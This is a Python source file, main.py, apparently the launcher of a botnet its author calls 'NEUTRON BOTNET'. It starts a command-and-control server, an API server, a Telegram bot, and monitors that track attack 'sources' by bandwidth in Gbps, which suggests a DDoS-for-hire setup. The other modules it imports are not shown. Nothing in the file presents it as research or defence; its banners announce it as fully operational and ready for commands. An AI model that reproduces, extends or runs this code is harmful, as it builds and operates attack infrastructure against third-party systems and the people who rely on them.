# main.py
"""
Entry Point - Start C2 Server, API Server, and Telegram Bot
Author: NEUTRONNNN_KILLER
"""

import asyncio
import threading
import sys
import os
from datetime import datetime

# Add current directory to path
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

from config import config
from database import DatabaseManager
from c2_server import C2Server
from bandwidth_manager import BandwidthManager
from attack_monitor import AttackMonitor
from source_manager import SourceManager
from key_manager import KeyManager
from user_manager import UserManager

def start_c2():
    """Start C2 Server in separate thread"""
    async def run_c2():
        c2 = C2Server(config.C2_HOST, config.C2_PORT, config.C2_SECRET_KEY)
        await c2.start()
    
    asyncio.run(run_c2())

def start_api():
    """Start API Server"""
    import uvicorn
    from api_server import app
    uvicorn.run(app, host=config.API_HOST, port=config.API_PORT)

def start_telegram():
    """Start Telegram Bot"""
    from telegram_bot import main as tg_main
    asyncio.run(tg_main())

def start_bandwidth_monitor():
    """Start Bandwidth Monitor"""
    async def run_monitor():
        bm = BandwidthManager()
        # Add default sources
        for source in config.DEFAULT_SOURCES:
            from bandwidth_manager import SourceInfo
            bm.add_source(SourceInfo(
                id=source.get("id", source["ip"]),
                ip=source["ip"],
                port=source["port"],
                bandwidth_capacity=source["bandwidth_gbps"],
                current_load=0,
                status="offline",
                location=source.get("location", "Unknown")
            ))
        print(f"📊 Bandwidth Manager started - Total capacity: {bm.get_total_capacity()} Gbps")
        
        # Keep running
        while True:
            await asyncio.sleep(60)
    
    asyncio.run(run_monitor())

def start_attack_monitor():
    """Start Attack Monitor"""
    async def run_monitor():
        db = DatabaseManager(config.DATABASE_URL)
        monitor = AttackMonitor(db)
        await monitor.start_monitoring()
        
        while True:
            await asyncio.sleep(1)
    
    asyncio.run(run_monitor())

def start_source_manager():
    """Start Source Manager"""
    async def run_manager():
        db = DatabaseManager(config.DATABASE_URL)
        manager = SourceManager(db)
        await manager.start_monitoring()
        
        while True:
            await asyncio.sleep(1)
    
    asyncio.run(run_manager())

def main():
    """Main entry point"""
    print("""
    ╔══════════════════════════════════════════════════════════════╗
    ║                                                              ║
    ║     🔥 NEUTRON BOTNET - COMPLETE SYSTEM STARTING... 🔥      ║
    ║                                                              ║
    ║     Author: NEUTRONNNN_KILLER                                ║
    ║     Version: 2.0.0                                          ║
    ║     Status: FULLY OPERATIONAL                               ║
    ║                                                              ║
    ╚══════════════════════════════════════════════════════════════╝
    """)
    
    print(f"\n[*] Configuration loaded:")
    print(f"    - C2 Server: {config.C2_HOST}:{config.C2_PORT}")
    print(f"    - API Server: {config.API_HOST}:{config.API_PORT}")
    print(f"    - Database: {config.DATABASE_URL.split('@')[0].split('://')[1] if '@' in config.DATABASE_URL else config.DATABASE_URL}")
    print(f"    - Redis: {config.REDIS_URL}")
    
    # Initialize database
    print("\n[*] Initializing database...")
    db = DatabaseManager(config.DATABASE_URL)
    print("[✓] Database ready")
    
    # Start services
    print("\n[*] Starting services...")
    
    # Start C2 in thread
    c2_thread = threading.Thread(target=start_c2, daemon=True)
    c2_thread.start()
    print(f"[✓] C2 Server started on port {config.C2_PORT}")
    
    # Start API in thread
    api_thread = threading.Thread(target=start_api, daemon=True)
    api_thread.start()
    print(f"[✓] API Server started on port {config.API_PORT}")
    
    # Start Telegram in thread
    tg_thread = threading.Thread(target=start_telegram, daemon=True)
    tg_thread.start()
    print("[✓] Telegram Bot started")
    
    # Start monitors
    bm_thread = threading.Thread(target=start_bandwidth_monitor, daemon=True)
    bm_thread.start()
    print("[✓] Bandwidth Monitor started")
    
    am_thread = threading.Thread(target=start_attack_monitor, daemon=True)
    am_thread.start()
    print("[✓] Attack Monitor started")
    
    sm_thread = threading.Thread(target=start_source_manager, daemon=True)
    sm_thread.start()
    print("[✓] Source Manager started")
    
    print("""
    ╔══════════════════════════════════════════════════════════════╗
    ║                                                              ║
    ║     ✅ ALL SYSTEMS ONLINE - READY FOR COMMANDS ✅           ║
    ║                                                              ║
    ║     API Endpoint: http://localhost:8000/docs                ║
    ║     C2 Server: ws://localhost:5555                          ║
    ║     Telegram Bot: @YOUR_BOT_USERNAME                        ║
    ║                                                              ║
    ║     Press Ctrl+C to stop all services                       ║
    ║                                                              ║
    ╚══════════════════════════════════════════════════════════════╝
    """)
    
    try:
        # Keep main thread alive
        while True:
            import time
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\n[*] Shutting down all services...")
        print("[✓] All services stopped")
        sys.exit(0)

if __name__ == "__main__":
    main()